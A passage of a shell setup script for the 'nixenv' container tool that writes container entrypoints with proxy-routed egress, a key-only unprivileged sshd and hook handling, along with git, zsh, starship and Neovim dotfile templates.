    cat >> "$HOME_DIR/.ssh/config" <<EOF

# nixenv-egress (auto-added on restricted projects; delete this block to opt out)
# Internal names (sibling containers, *.local/*.internal) connect DIRECTLY;
# everything else tunnels out through the egress proxy's CONNECT.
Host * !localhost !127.0.0.1 !$_ephost !*.local !*.internal !*.localhost !$_cpfx-*
    ProxyCommand $PROFILE/bin/socat - PROXY:$_ephost:%h:%p,proxyport=$_epport
EOF
    chmod 600 "$HOME_DIR/.ssh/config" 2>/dev/null || true
  fi
  # yarn 1.x ignores proxy ENV VARS entirely — it only reads .yarnrc/.npmrc.
  # Write both (marker-guarded) so yarn/npm work under restriction.
  if ! grep -q 'nixenv-egress' "$HOME_DIR/.yarnrc" 2>/dev/null; then
    cat >> "$HOME_DIR/.yarnrc" <<EOF
# nixenv-egress
proxy "$NIXENV_EGRESS_PROXY"
https-proxy "$NIXENV_EGRESS_PROXY"
# yarn's self-update check bypasses proxy config entirely (hangs + retries on
# an internal network) — and store-managed yarn can never self-update anyway.
disable-self-update-check true
EOF
  fi
  if ! grep -q 'nixenv-egress' "$HOME_DIR/.npmrc" 2>/dev/null; then
    cat >> "$HOME_DIR/.npmrc" <<EOF
# nixenv-egress
proxy=$NIXENV_EGRESS_PROXY
https-proxy=$NIXENV_EGRESS_PROXY
noproxy=$_noproxy
EOF
  fi
fi

# --- Project environment (<project>/env) ------------------------------------
# nixenv parses the host-side <project>/env and mounts the result, a file of
# `export KEY='value'` lines it quoted itself, read-only here. Sourced LAST in
# .zshenv so its values win over the defaults above (names nixenv sets are
# refused on the host), and at every login, so a 'start' that refreshed it
# reaches new shells without a restart. Hooks and services get it in the
# background block below.
echo 'if [ -r /etc/nixenv/env.sh ]; then . /etc/nixenv/env.sh; fi' >> "$HOME_DIR/.zshenv"

# --- Custom /etc/hosts ------------------------------------------------------
# If /etc/hosts is writable (nixenv bind-mounted one we own), rebuild it from
# base entries + two optional extra sources, in order:
#   1. the project flake's declared entries, shipped in its profile as
#      $NIXENV_EXTRA_PROFILE/etc/hosts.extra (see the flake template);
#   2. the host-side /etc/hosts.extra (local-only override, via the 'host' helper).
# When /etc/hosts is the engine-managed root-owned default this is skipped (we
# can't and needn't touch it). Regenerating (not appending) is idempotent.
if [ -w /etc/hosts ]; then
  # To reach a project's PUBLIC URL from inside, point the name at 127.0.0.1 —
  # the loopback relay above forwards to the proxy, which routes on the Host
  # header. (curl/libcurl force *.localhost to loopback anyway, ignoring this
  # file, so loopback is the one form that works for every client.)
  {
    printf '127.0.0.1\tlocalhost\n'
    printf '::1\tlocalhost ip6-localhost ip6-loopback\n'
    printf '127.0.1.1\t%s\n' "$(hostname 2>/dev/null || echo "${NIXENV_PROJECT:-localhost}")"
    [ -n "${NIXENV_EXTRA_PROFILE:-}" ] && [ -f "$NIXENV_EXTRA_PROFILE/etc/hosts.extra" ] && cat "$NIXENV_EXTRA_PROFILE/etc/hosts.extra"
    [ -f /etc/hosts.extra ] && cat /etc/hosts.extra
  } > /etc/hosts 2>/dev/null || true
fi

# =============================================================================
# Command mode: run the given command as the (already non-root) user, then exit.
# =============================================================================
if [ "$#" -gt 0 ]; then
  _extra=""
  [ -n "${NIXENV_EXTRA_PROFILE:-}" ] && [ -d "$NIXENV_EXTRA_PROFILE/bin" ] && _extra="$NIXENV_EXTRA_PROFILE/bin:"
  export PATH="$HOME/.local/bin:${_extra}$PROFILE/bin:$HOME/.cargo/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
  exec "$ZSH_BIN" -lc 'exec "$@"' zsh "$@"
fi

# =============================================================================
# Service mode: unprivileged sshd under runit. All paths live under the writable
# HOME so nothing needs root. sshd runs as this user; only this user can log in,
# so no setuid/privsep is required.
# =============================================================================
SSHD="$PROFILE/bin/sshd";             [ -x "$SSHD" ]      || SSHD="$(command -v sshd || true)"
SSHKEYGEN="$PROFILE/bin/ssh-keygen";  [ -x "$SSHKEYGEN" ] || SSHKEYGEN="$(command -v ssh-keygen || true)"
RUNSV="$PROFILE/bin/runsv";           [ -x "$RUNSV" ]     || RUNSV="$(command -v runsv || true)"
[ -n "$SSHD" ]  || { echo "nixenv: sshd not found in profile"; exit 1; }
[ -n "$RUNSV" ] || { echo "nixenv: runsv (runit) not found in profile"; exit 1; }

SVROOT="$HOME_DIR/.nixenv-sv"      # runit service tree (sshd + project services)
SSHRUN="$HOME_DIR/.nixenv-sshd"    # sshd config + keys
mkdir -p "$SVROOT/sshd" "$SSHRUN"

# Host key. nixenv generates it on the HOST and mounts it read-only,
# so the host can pin its fingerprint before the first connection. sshd refuses
# a private key others can read, and a bind mount keeps the host's mode/owner,
# so use a private copy. Containers started without the mount (older nixenv)
# fall back to keys generated in the writable HOME.
if [ -r /etc/nixenv/ssh_host_ed25519_key ]; then
  cp /etc/nixenv/ssh_host_ed25519_key "$SSHRUN/ssh_host_ed25519_key"
  chmod 600 "$SSHRUN/ssh_host_ed25519_key"
  HOSTKEYS="$SSHRUN/ssh_host_ed25519_key"
else
  for t in ed25519 rsa; do
    f="$HOME_DIR/.ssh/ssh_host_${t}_key"
    [ -f "$f" ] || "$SSHKEYGEN" -t "$t" -f "$f" -N "" -q
  done
  HOSTKEYS="$HOME_DIR/.ssh/ssh_host_ed25519_key $HOME_DIR/.ssh/ssh_host_rsa_key"
fi

# No authorized_keys is built from the home volume: the container must never be
# able to authorise a key itself. sshd reads ONLY the host-generated file that
# cmd_run bind-mounts read-only at /etc/nixenv/authorized_keys.

SFTP="$(ls "$PROFILE"/libexec/sftp-server 2>/dev/null || ls "$PROFILE"/libexec/openssh/sftp-server 2>/dev/null || true)"

{
  echo "Port $SSHD_PORT"
  for k in $HOSTKEYS; do echo "HostKey $k"; done
  echo "PidFile $SSHRUN/sshd.pid"
  echo "PermitRootLogin no"
  # KEY-ONLY login. This sshd listens on every interface in the
  # container, so it is reachable from other projects on nixenv_net and — for
  # restricted projects — through the proxy's relays. The only key it accepts is
  # the per-project one nixenv generated on the HOST, mounted read-only: another
  # project has no copy of it, and nothing inside this container can add one.
  echo "PubkeyAuthentication yes"
  echo "AuthenticationMethods publickey"
  echo "PasswordAuthentication no"
  echo "PermitEmptyPasswords no"
  echo "KbdInteractiveAuthentication no"
  echo "AuthorizedKeysFile /etc/nixenv/authorized_keys"
  echo "AllowUsers $APP_USER"
  echo "UsePAM no"
  echo "StrictModes no"          # bind-mounted HOME perms vary; don't reject keys
  echo "PrintMotd no"
  echo "AcceptEnv LANG LC_* ZMX_SESSION"
  [ -n "$SFTP" ] && echo "Subsystem sftp $SFTP"
} > "$SSHRUN/sshd_config"

cat > "$SVROOT/sshd/run" <<RUN
#!/bin/sh
exec "$SSHD" -D -e -f "$SSHRUN/sshd_config"
RUN
chmod +x "$SVROOT/sshd/run"

# --- Project services -------------------------------------------------------
# A project can ship runit services in its repo at <repo>/.nixenv/sv/<name>/run
# (an executable run script that exec's a FOREGROUND process), discovered at
# $APP_MOUNT/.nixenv/sv. Each is wrapped into a supervised service that runs as
# this user, next to sshd. Example for supervisord:
#   #!/bin/sh
#   exec supervisord -n -c "$NIXENV_APP_MOUNT/supervisord.conf"
# 1. Refresh declared services into the (persistent) service tree. Two sources,
# repo LAST so a project can override a service its flake/template ships:
#   $NIXENV_EXTRA_PROFILE/sv/<name>/run   declared by the project flake
#   $APP_MOUNT/.nixenv/sv/<name>/run      committed in the repo
for _svsrc in "${NIXENV_EXTRA_PROFILE:-}/sv" "$APP_MOUNT/.nixenv/sv"; do
  [ -d "$_svsrc" ] || continue
  for d in "$_svsrc"/*/; do
    [ -f "${d}run" ] || continue
    sname="$(basename "$d")"
    mkdir -p "$SVROOT/$sname"
    # rm first: the previous copy inherited the Nix store's read-only mode, so
    # a plain `cp` over it fails with "Permission denied" on every later boot.
    rm -f "$SVROOT/$sname/run"
    cp "${d}run" "$SVROOT/$sname/run" && chmod 0755 "$SVROOT/$sname/run"
  done
done

# PATH for hooks AND all services: the user's ~/.local/bin first, then the
# project profile (extra tooling), then base — so a hook can call binaries the
# project flake ships (e.g. a <project>-setup script) and a service can use e.g.
# supervisord. This MUST come before the hooks below: they run in this process
# and inherit this PATH. Same order as .zshenv/.zshrc, so a tool resolves the
# same way in a login shell, a hook and a runit service.
mkdir -p "$HOME/.local/bin"   # so `pip install --user` & friends land on PATH
_extra=""
[ -n "${NIXENV_EXTRA_PROFILE:-}" ] && [ -d "$NIXENV_EXTRA_PROFILE/bin" ] && _extra="$NIXENV_EXTRA_PROFILE/bin:"
export PATH="$HOME/.local/bin:${_extra}$PROFILE/bin:$HOME/.cargo/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

# 1a. Loopback relay to the shared proxy ------------------------------------
# curl/libcurl implement RFC 6761 internally: they resolve `localhost` and ANY
# `*.localhost` name to 127.0.0.1, ignoring /etc/hosts and DNS. So pointing
# <project>-<port>.<domain> at the proxy's IP in /etc/hosts does NOT work for
# curl, PHP ext-curl, Guzzle, Symfony HttpClient, …
# Fix: make loopback correct — relay 127.0.0.1:443/:80 to the proxy container.
# It's a raw TCP relay, so TLS stays end-to-end with caddy (SNI + Host header
# arrive intact → the wildcard cert matches and routing works). Needs
# net.ipv4.ip_unprivileged_port_start=0 on this container (set by 'run').
if [ -n "${NIXENV_PROXY_NAME:-}" ] && [ -x "$PROFILE/bin/socat" ]; then
  for _pp in 443 80; do
    mkdir -p "$SVROOT/proxy-relay-$_pp"
    # The proxy may not be up yet ('run' starts it AFTER this container), so the
    # service waits for it to resolve instead of failing. Exiting lets runsv
    # retry; the sleep throttles that to once every 5s.
    cat > "$SVROOT/proxy-relay-$_pp/run" <<RELAY
#!/bin/sh
getent hosts "$NIXENV_PROXY_NAME" >/dev/null 2>&1 || { sleep 5; exit 0; }
exec "$PROFILE/bin/socat" TCP4-LISTEN:$_pp,bind=127.0.0.1,fork,reuseaddr TCP:$NIXENV_PROXY_NAME:$_pp
RELAY
    chmod +x "$SVROOT/proxy-relay-$_pp/run"
  done
  echo "nixenv: loopback relay 127.0.0.1:443/:80 → $NIXENV_PROXY_NAME (public URLs work in-container)"
fi

# sshd is started FIRST (step 3 execs its runsv as PID 1) and everything that
# runs project code — the egress wait, the hooks, the project services — runs in
# a background block next to it. A hook that dies, hangs or calls `exit` must
# never take sshd down with it: under `set -e`, dash ends the WHOLE script on a
# "command not found" at the top level of a sourced file, even in `. f || …`,
# which killed PID 1 before sshd started and locked the user out.
HOOK_STATUS="$HOME_DIR/.nixenv-hooks.status"   # ok | failed …, read by the host
echo "starting" > "$HOOK_STATUS" 2>/dev/null || true

(
# 1a1. <project>/env for the hooks and every project service (they inherit
# this block's environment). Here, not in the main script, so nothing in it
# reaches sshd's setup. `sh -n` first: a syntax error in a sourced file would
# end this whole block (no services), and 'start' may be rewriting it.
if [ -r /etc/nixenv/env.sh ] && sh -n /etc/nixenv/env.sh 2>/dev/null; then . /etc/nixenv/env.sh; fi

# 1a2. On a restricted project the proxy is the ONLY route out, and the hook
# below may need it immediately (template first-run setup: composer/npm/wp-cli).
# 'run' starts the proxy first, but give DNS a moment to settle rather than
# letting the very first fetch fail with "could not resolve proxy".
if [ -n "${NIXENV_EGRESS_PROXY:-}" ]; then
  _pn="${NIXENV_EGRESS_PROXY#http://}"; _pn="${_pn%%:*}"
  _i=0
  while ! getent hosts "$_pn" >/dev/null 2>&1; do
    _i=$((_i+1))
    [ "$_i" -ge 20 ] && { echo "nixenv: WARNING egress proxy '$_pn' unreachable — network will fail"; break; }
    [ "$_i" = 1 ] && echo "nixenv: waiting for the egress proxy ($_pn)…"
    sleep 1
  done
fi

# 1b. Startup hooks. Every hook file that exists is sourced, in order:
#   $NIXENV_EXTRA_PROFILE/etc/nixenv-hooks.sh  (declared in the project flake)
#   $APP_MOUNT/.nixenv/hooks.sh                (committed in the repo)
#   $HOME/.nixenv-hooks.sh                     (local, in the home volume)
# Files are SOURCED, so top-level code in them runs right away; additionally, if
# the function `nixenv_pre_ssh_start` is defined, it is called after sourcing.
# (Top-level = every hook file accumulates; the function = last definition wins,
# so a repo/home hook can override the flake's.)
# Hooks run AFTER PATH is set (project profile first) and the service tree is
# refreshed, but BEFORE the project services start — so they can call binaries
# from the project flake and create $HOME/.nixenv-sv/<name>/run entries that get
# supervised in this same boot, seed config, wait on a dependency, etc. sshd is
# already up, so you can log in while they run.
# They run in their OWN subshell with errexit off: a failing command, a missing
# binary or an `exit` ends only that subshell. Variables they set or export do
# NOT reach the services — set those in the sv/<name>/run script. A failing hook
# warns, is recorded in $HOOK_STATUS, and never blocks the services.
if (
  set +e
  _bad=""
  for _hook in "${NIXENV_EXTRA_PROFILE:-}/etc/nixenv-hooks.sh" \
               "$APP_MOUNT/.nixenv/hooks.sh" \
               "$HOME_DIR/.nixenv-hooks.sh"; do
    [ -f "$_hook" ] || continue
    echo "nixenv: sourcing hooks $_hook"
    echo "running $_hook" > "$HOOK_STATUS" 2>/dev/null
    . "$_hook" || { echo "nixenv: WARNING hook $_hook returned non-zero"; _bad="$_bad $_hook"; }
  done
  if command -v nixenv_pre_ssh_start >/dev/null 2>&1; then
    echo "nixenv: running hook nixenv_pre_ssh_start"
    echo "running nixenv_pre_ssh_start" > "$HOOK_STATUS" 2>/dev/null
    nixenv_pre_ssh_start || { echo "nixenv: WARNING nixenv_pre_ssh_start returned non-zero"; _bad="$_bad nixenv_pre_ssh_start"; }
  fi
  if [ -n "$_bad" ]; then
    echo "failed:$_bad" > "$HOOK_STATUS" 2>/dev/null
    exit 1
  fi
  echo "ok" > "$HOOK_STATUS" 2>/dev/null
  exit 0
); then
  :
else
  _rc=$?
  # Still "running <hook>" = the hook aborted the subshell (exit, fatal error).
  _st="$(cat "$HOOK_STATUS" 2>/dev/null || true)"
  case "$_st" in
    running\ *) echo "failed: ${_st#running } aborted (exit $_rc)" > "$HOOK_STATUS" 2>/dev/null || true ;;
  esac
  echo "nixenv: WARNING startup hooks failed — $(cat "$HOOK_STATUS" 2>/dev/null || echo "exit $_rc"); starting services anyway"
fi

# 2. Supervise EVERY service dir now present in $SVROOT (repo-declared, created
# by a startup hook, or installed there directly by a project setup script) —
# not just the ones discovered this boot. $SVROOT persists in the home volume;
# mimic runsvdir semantics (which we can't use: it spawns runsv via PATH and
# that lookup fails here). Remove a service by deleting its $SVROOT/<name> dir.
project_services=""
for d in "$SVROOT"/*/; do
  [ -f "${d}run" ] || continue
  sname="$(basename "$d")"
  [ "$sname" = "sshd" ] && continue   # sshd is PID 1's own runsv below
  project_services="$project_services $sname"
done
if [ -n "$project_services" ]; then echo "nixenv: project services:$project_services"; fi

# runsvdir would be the natural multi-service supervisor, but in this container
# it can't locate its runsv children — so we start each extra service under its
# own runsv (background). When this block exits they are re-parented to PID 1,
# sshd's runsv, which reaps any child.
for s in $project_services; do
  "$RUNSV" "$SVROOT/$s" &
done
) &

# 3. sshd's runsv is PID 1, started right away whatever the hooks do.
echo "nixenv: unprivileged sshd ready on :$SSHD_PORT as '$APP_USER' (per-project key only)"
exec "$RUNSV" "$SVROOT/sshd"
NIXENV_ENTRYPOINT

  cat > "$c/deploy-entrypoint.sh" <<'NIXENV_DEPLOY_ENTRYPOINT'
#!/bin/sh
# =============================================================================
# 'nixenv deploy' container entrypoint — a throwaway shell for deploying.
# =============================================================================
# Deliberately NOT the project entrypoint: what that one runs from the app
# volume (repo hooks, repo services) is writable from the dev container, and
# this one holds your forwarded agent. So: no hooks, no services, the same
# tools as the dev container (project + base profile), a tmpfs HOME rebuilt
# from the embedded skeleton + your git identity/credentials, and an sshd that
# listens on loopback ONLY — the host reaches it through '<engine> exec …
# socat', never over a network.
# =============================================================================
set -eu

APP_USER="${APP_USER:-app}"
PROFILE="${PROFILE:-/nix/var/nix/profiles/shared}"
HOME_DIR="${HOME:-/home/$APP_USER}"
SSHD_PORT="${SSHD_PORT:-2222}"
APP_MOUNT="${NIXENV_APP_MOUNT:-/app}"
CA_BUNDLE="$PROFILE/etc/ssl/certs/ca-bundle.crt"

# HOME is a fresh tmpfs: lay the skeleton down (shell/editor config), minus the
# example ssh config, which is replaced below.
[ -d /etc/nixenv/home-skel ] && cp -R /etc/nixenv/home-skel/. "$HOME_DIR/" 2>/dev/null || true
mkdir -p "$HOME_DIR/.ssh" "$HOME_DIR/.cache/omz" "$HOME_DIR/.local/bin" "$HOME_DIR/.nixenv-sshd"
chmod 700 "$HOME_DIR" "$HOME_DIR/.ssh"

# PATH: same order as the dev container — ~/.local/bin, project, base.
_extra=""
[ -n "${NIXENV_EXTRA_PROFILE:-}" ] && [ -d "$NIXENV_EXTRA_PROFILE/bin" ] && _extra="$NIXENV_EXTRA_PROFILE/bin:"
cat > "$HOME_DIR/.zshenv" <<EOF
export PROFILE="$PROFILE"
export NIXENV_PROJECT="${NIXENV_PROJECT:-}"
export NIXENV_APP_MOUNT="$APP_MOUNT"
export NIXENV_EXTRA_PROFILE="${NIXENV_EXTRA_PROFILE:-}"
export NIXENV_DEPLOY=1
export NIXENV_DEPLOY_STATE="${NIXENV_DEPLOY_STATE:-/deploy}"
export PATH="\$HOME/.local/bin:$_extra$PROFILE/bin:\$HOME/.cargo/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
export ZSH="$PROFILE/share/oh-my-zsh"
export ZSH_CACHE_DIR="\$HOME/.cache/omz"
export SSL_CERT_FILE="$CA_BUNDLE"
export NIX_SSL_CERT_FILE="$CA_BUNDLE"
export CURL_CA_BUNDLE="$CA_BUNDLE"
export GIT_SSL_CAINFO="$CA_BUNDLE"
export EDITOR=vim
export LANG=C.UTF-8
# The repo's .git/config is writable from the dev container. Override the keys
# that run a program on ordinary git commands (they win over repo config).
# Other routes remain (aliases, filter drivers) — treat the code as untrusted.
export GIT_CONFIG_COUNT=3
export GIT_CONFIG_KEY_0=core.fsmonitor   GIT_CONFIG_VALUE_0=false
export GIT_CONFIG_KEY_1=core.hooksPath   GIT_CONFIG_VALUE_1=/dev/null
export GIT_CONFIG_KEY_2=core.sshCommand  GIT_CONFIG_VALUE_2=ssh
EOF

# Shell history outlives the tmpfs HOME in the deploy state volume (DEP-05) —
# never in the dev home volume: commands typed here can carry production
# secrets. oh-my-zsh keeps HISTFILE when it is already set.
_state="${NIXENV_DEPLOY_STATE:-/deploy}"
if [ -d "$_state" ] && [ -w "$_state" ]; then
  touch "$_state/.zsh_history" && chmod 600 "$_state/.zsh_history"
  echo "export HISTFILE=\"$_state/.zsh_history\"" >> "$HOME_DIR/.zshenv"
fi

# Git identity: the seed's file, mounted by 'deploy' (the skeleton .gitconfig
# includes it). Credentials: the dev container's ~/.git-credentials (its home
# volume, at /etc/nixenv/dev-home) FIRST, so deploy pushes with whatever works
# for the developer; the seed's copy (~/.git-credentials) as fallback. Only the
# store helper's DATA file is read from the dev volume — this helper config is
# ours, and nothing else from that volume is sourced.
{
  echo "[credential]"
  if [ -f /etc/nixenv/dev-home/.git-credentials ]; then
    printf '\thelper = store --file=/etc/nixenv/dev-home/.git-credentials\n'
  fi
  printf '\thelper = store\n'
} > "$HOME_DIR/.gitconfig.credentials"
# <project>/deploy_gitconfig: anything else, e.g. a pushInsteadOf.
if [ -f /etc/nixenv/deploy_gitconfig ]; then
  printf '\n# <project>/deploy_gitconfig (host side, read-only here)\n[include]\n\tpath = /etc/nixenv/deploy_gitconfig\n' >> "$HOME_DIR/.gitconfig"
fi

# Egress: the deploy network is --internal; squid (the project's allowed_hosts
# + deploy_hosts) is the only way out — HTTP via the env vars, ssh via CONNECT.
# Without any allowed host there is no proxy and no network at all.
# ssh refuses a config file (Include'd ones too) that its group or others can
# write, and the bind mount keeps the host file's mode: a 664 from umask 002
# broke every Host in it. Copy it into the tmpfs HOME, mode 600 (like the host
# key below); the host file is never touched.
if [ -f /etc/nixenv/deploy_ssh_config ]; then
  cp /etc/nixenv/deploy_ssh_config "$HOME_DIR/.ssh/deploy_ssh_config"
  chmod 600 "$HOME_DIR/.ssh/deploy_ssh_config"
fi
{
  if [ -f "$HOME_DIR/.ssh/deploy_ssh_config" ]; then
    echo "# Your host-side <project>/deploy_ssh_config (a copy made at start)."
    echo "Include $HOME_DIR/.ssh/deploy_ssh_config"
    echo
  fi
  if [ -n "${NIXENV_EGRESS_PROXY:-}" ]; then
    _ep="${NIXENV_EGRESS_PROXY#http://}"; _ep="${_ep%/}"
    _ephost="${_ep%%:*}"; _epport="${_ep##*:}"
    echo "# nixenv-egress: everything tunnels through the egress proxy's CONNECT."
    echo "Host * !localhost !127.0.0.1 !$_ephost"
    echo "    ProxyCommand $PROFILE/bin/socat - PROXY:$_ephost:%h:%p,proxyport=$_epport"
    echo
  fi
  # Known hosts outlive the tmpfs HOME: <project>/deploy_known_hosts on the
  # host, mounted read-write. First contact is trust-on-first-use; a CHANGED
  # key is still refused.
  if [ -f /etc/nixenv/known_hosts ]; then
    echo "Host *"
    echo "    UserKnownHostsFile /etc/nixenv/known_hosts"
    echo "    StrictHostKeyChecking accept-new"
  fi
} > "$HOME_DIR/.ssh/config"
chmod 600 "$HOME_DIR/.ssh/config"
if [ -n "${NIXENV_EGRESS_PROXY:-}" ]; then
  cat >> "$HOME_DIR/.zshenv" <<EOF
export HTTP_PROXY="$NIXENV_EGRESS_PROXY" HTTPS_PROXY="$NIXENV_EGRESS_PROXY"
export http_proxy="$NIXENV_EGRESS_PROXY" https_proxy="$NIXENV_EGRESS_PROXY"
export NO_PROXY="localhost,127.0.0.1,::1" no_proxy="localhost,127.0.0.1,::1"
EOF
fi

# <project>/env: parsed and quoted by nixenv on the HOST (the dev container
# can't write it), mounted read-only. Last, so its values win over the
# defaults above; names nixenv sets are refused on the host.
echo 'if [ -r /etc/nixenv/env.sh ]; then . /etc/nixenv/env.sh; fi' >> "$HOME_DIR/.zshenv"

SSHD="$PROFILE/bin/sshd"
[ -x "$SSHD" ] || { echo "nixenv: sshd not found in profile"; exit 1; }
SSHRUN="$HOME_DIR/.nixenv-sshd"
cp /etc/nixenv/ssh_host_ed25519_key "$SSHRUN/ssh_host_ed25519_key"
chmod 600 "$SSHRUN/ssh_host_ed25519_key"

{
  # Loopback only: the host connects through '<engine> exec … socat'. Nothing
  # on any network — dev containers included — can reach this sshd.
  echo "ListenAddress 127.0.0.1"
  echo "Port $SSHD_PORT"
  echo "HostKey $SSHRUN/ssh_host_ed25519_key"
  echo "PidFile $SSHRUN/sshd.pid"
  echo "PermitRootLogin no"
  echo "PubkeyAuthentication yes"
  echo "AuthenticationMethods publickey"
  echo "PasswordAuthentication no"
  echo "PermitEmptyPasswords no"
  echo "KbdInteractiveAuthentication no"
  echo "AuthorizedKeysFile /etc/nixenv/authorized_keys"
  echo "AllowUsers $APP_USER"
  echo "UsePAM no"
  echo "StrictModes no"
  echo "PrintMotd no"
  # The agent is the point of this container; nothing else is forwarded.
  echo "AllowAgentForwarding yes"
  echo "AllowTcpForwarding no"
  echo "AllowStreamLocalForwarding no"
  echo "X11Forwarding no"
  echo "PermitTunnel no"
  echo "PermitUserRC no"
  echo "PermitUserEnvironment no"
  echo "AcceptEnv LANG LC_*"
} > "$SSHRUN/sshd_config"

exec "$SSHD" -D -e -f "$SSHRUN/sshd_config"
NIXENV_DEPLOY_ENTRYPOINT

  cat > "$c/home-skel/.zshrc" <<'NIXENV_ZSHRC'
# =============================================================================
# .zshrc for the shared-store runtime container (per-project HOME)
# =============================================================================
# Oh My Zsh, its plugins, and the zsh-* plugins all come from the shared Nix
# store mounted read-only at /nix. Only writable, per-container state (cache,
# zcompdump) lives in the mounted project home / tmp.
# =============================================================================

# --- Oh My Zsh (from the shared Nix store) ---
export ZSH="${ZSH:-$PROFILE/share/oh-my-zsh}"
# $ZSH is read-only (Nix store), so OMZ must never self-update and must write
# its cache somewhere writable.
export ZSH_CACHE_DIR="${ZSH_CACHE_DIR:-/tmp/omz-cache}"
mkdir -p "$ZSH_CACHE_DIR"
DISABLE_AUTO_UPDATE=true
DISABLE_UPDATE_PROMPT=true
ZSH_THEME="robbyrussell"
plugins=(git z fzf docker rust golang node npm python pip)
source "$ZSH/oh-my-zsh.sh"

# --- Profiles on PATH ---
# Keep ~/.local/bin first and the per-project profile (extra tooling, e.g. a
# pinned PHP) AHEAD of the base profile, matching the order .zshenv set —
# otherwise base tools shadow the project's pinned versions. oh-my-zsh above may
# have reordered PATH, so re-assert.
_nixenv_pp=""
[ -n "${NIXENV_EXTRA_PROFILE:-}" ] && [ -d "$NIXENV_EXTRA_PROFILE/bin" ] && _nixenv_pp="$NIXENV_EXTRA_PROFILE/bin:"
export PATH="$HOME/.local/bin:${_nixenv_pp}$PROFILE/bin:$HOME/.cargo/bin:$PATH"

# --- Integrations ---
eval "$(fzf --zsh 2>/dev/null || true)"
eval "$(zoxide init zsh)"
eval "$(direnv hook zsh)"
eval "$(starship init zsh)"

# --- Zsh plugins from the shared store ---
source "$PROFILE/share/zsh-autosuggestions/zsh-autosuggestions.zsh" 2>/dev/null || true
source "$PROFILE/share/zsh-syntax-highlighting/zsh-syntax-highlighting.zsh" 2>/dev/null || true

export EDITOR=vim
export LANG="${LANG:-C.UTF-8}"

# Jump into the mounted repo on login (path set by the entrypoint's .zshenv).
_nixenv_app="${NIXENV_APP_MOUNT:-/app}"
[ -d "$_nixenv_app" ] && cd "$_nixenv_app" 2>/dev/null || true
NIXENV_ZSHRC

  cat > "$c/home-skel/.gitconfig" <<'NIXENV_GITCONFIG'
[include]
	path = ~/.gitconfig.identity
	path = ~/.gitconfig.credentials

# Sensible modern defaults, mostly from how git's own core developers configure
# git: https://blog.gitbutler.com/how-git-core-devs-configure-git#tldr
[init]
	defaultBranch = main
[column]
	ui = auto
[branch]
	sort = -committerdate
[tag]
	sort = version:refname
[core]
	pager = delta
	excludesfile = ~/.gitignore
[interactive]
	diffFilter = delta --color-only
[delta]
	navigate = true
	side-by-side = true
[merge]
	conflictstyle = diff3
[diff]
	algorithm = histogram
	colorMoved = plain
	mnemonicPrefix = true
	renames = true
[push]
	default = simple
	autoSetupRemote = true
	followTags = true
[fetch]
	prune = true
	pruneTags = true
	all = true
[help]
	autocorrect = prompt
[commit]
	verbose = true
[rerere]
	enabled = true
	autoupdate = true
[rebase]
	autoSquash = true
	autoStash = true
	updateRefs = true
NIXENV_GITCONFIG

  cat > "$c/home-skel/.gitignore" <<'NIXENV_GITIGNORE'
# Global gitignore (git core.excludesfile). Personal / OS / editor noise only —
# project-specific ignores belong in each repo's own .gitignore.
.DS_Store
*.swp
*~
.idea/
.vscode/
NIXENV_GITIGNORE

  cat > "$c/home-skel/.config/starship.toml" <<'NIXENV_STARSHIP'
[character]
success_symbol = "[➜](bold green)"
error_symbol = "[✗](bold red)"

# Show the nixenv project name (set per container via $NIXENV_PROJECT).
[env_var.NIXENV_PROJECT]
variable = "NIXENV_PROJECT"
symbol = "📂 "
style = "bold blue"
format = "[$symbol$env_value]($style) "

# Show the zmx session name when inside one ($ZMX_SESSION set by zmx).
[env_var.ZMX_SESSION]
variable = "ZMX_SESSION"
symbol = "⇌ "
style = "bold magenta"
format = "[$symbol$env_value]($style) "

# The container hostname is set to the project name, so show it too.
[hostname]
ssh_only = false
style = "bold green"
format = "[$hostname]($style) "

[container]
format = '[$symbol]($style) '
symbol = "📦"

[nix_shell]
symbol = "❄️ "

[rust]
symbol = "🦀 "

[golang]
symbol = "🐹 "

[nodejs]
symbol = "⬢ "

[python]
symbol = "🐍 "

[php]
symbol = "🐘 "
NIXENV_STARSHIP

  cat > "$c/home-skel/.vimrc" <<'NIXENV_VIMRC'
set nocompatible
syntax on
set number
set expandtab shiftwidth=2 tabstop=2
set ignorecase smartcase
NIXENV_VIMRC

  # AstroNvim (Neovim distro) — self-contained bootstrap. On first `nvim` launch,
  # lazy.nvim installs AstroNvim + the language packs (needs network; persists in
  # the home volume). Language servers come from the base toolchain (on PATH), so
  # mason auto-install is disabled. VS Code-like theme + file tree + tabs.
  cat > "$c/home-skel/.config/nvim/init.lua" <<'NIXENV_NVIM'
-- =============================================================================
-- nixenv AstroNvim config (self-contained). Edit freely.
-- =============================================================================
vim.g.mapleader = " "
vim.g.maplocalleader = ","

-- Bootstrap lazy.nvim
local lazypath = vim.fn.stdpath("data") .. "/lazy/lazy.nvim"
if not (vim.uv or vim.loop).fs_stat(lazypath) then
  vim.fn.system({
    "git", "clone", "--filter=blob:none",
    "https://github.com/folke/lazy.nvim.git", "--branch=stable", lazypath,
  })
end
vim.opt.rtp:prepend(lazypath)

require("lazy").setup({
  -- Core: AstroNvim v6 (tracks the 6.x line; currently 6.0.5)
  {
    "AstroNvim/AstroNvim",
    version = "^6",
    import = "astronvim.plugins",
    opts = {
      mapleader = " ",
      maplocalleader = ",",
      icons_enabled = true,
    },
  },

  -- Community packs matching the BASE toolchain, which ships NO language
  -- runtimes: only bash + lua (for editing this config) work out of the box.
  -- For any real language, add the runtime AND its language server to the
  -- project's own flake, then enable the matching pack via a per-project
  -- <repo>/.nixenv/home/.config/nvim/ override + `nixenv sync-home`, e.g.
  --   { import = "astrocommunity.pack.python" }   (with pyright in the flake)
  "AstroNvim/astrocommunity",
  { import = "astrocommunity.pack.bash" },
  { import = "astrocommunity.pack.lua" },

  -- VS Code-like colorscheme (Mofiqul/vscode.nvim)
  { import = "astrocommunity.colorscheme.vscode-nvim" },
  { "AstroNvim/astroui", opts = { colorscheme = "vscode" } },

  -- Use language servers from the Nix profile (on PATH); don't let mason
  -- download its own copies at runtime.
  { "williamboman/mason-lspconfig.nvim", opts = { ensure_installed = {}, automatic_installation = false } },
  { "WhoIsSethDaniel/mason-tool-installer.nvim", opts = { ensure_installed = {} } },

  -- A couple of VS Code-ish defaults
  {
    "AstroNvim/astrocore",
    opts = {
      options = {
